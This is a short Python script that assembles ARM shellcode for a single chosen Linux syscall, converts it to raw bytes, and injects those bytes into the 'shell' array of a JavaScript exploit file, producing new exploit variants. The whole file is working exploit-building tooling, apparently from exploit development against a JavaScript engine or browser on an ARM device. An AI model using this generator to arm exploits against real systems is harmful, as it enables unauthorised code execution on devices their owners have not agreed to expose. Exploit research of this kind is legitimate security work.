import subprocess, sys, re
# generic: build shellcode calling one syscall with up to 4 immediate args
def gen(nr, a1=0,a2=0,a3=0,a4=0, name='p'):
    asm=f""".arm
.syntax unified
.global _start
_start:
    push {{r4-r11, lr}}
    mov r0, #{a1}
    mov r1, #{a2}
    mov r2, #{a3}
    mov r3, #{a4}
    mov r7, #{nr}
    svc #0
    pop {{r4-r11, pc}}
"""
    open(f'/tmp/{name}.s','w').write(asm)
    subprocess.run(['arm-linux-gnueabihf-as','-o',f'/tmp/{name}.o',f'/tmp/{name}.s'],check=True)
    subprocess.run(['arm-linux-gnueabihf-ld','-Ttext=0','-o',f'/tmp/{name}.elf',f'/tmp/{name}.o'],check=True)
    subprocess.run(['arm-linux-gnueabihf-objcopy','-O','binary',f'/tmp/{name}.elf',f'/tmp/{name}.bin'],check=True)
    b=open(f'/tmp/{name}.bin','rb').read()
    src=open('/home/ubuntu/ws/HackoogleMini/work/wip-2026-12-21/exploit_pidtid.js').read()
    js=re.sub(r'var shell=\[[^]]*\]','var shell=['+','.join(str(x) for x in b)+'];',src,count=1)
    open(f'/tmp/exploit_{name}.js','w').write(js)
    return len(b)
if __name__=='__main__':
    nr=int(sys.argv[1]); args=[int(x,0) for x in sys.argv[2:6]]
    while len(args)<4: args.append(0)
    nm=sys.argv[6] if len(sys.argv)>6 else 'sp%d'%nr
    print(nm,'len',gen(nr,*args,name=nm))
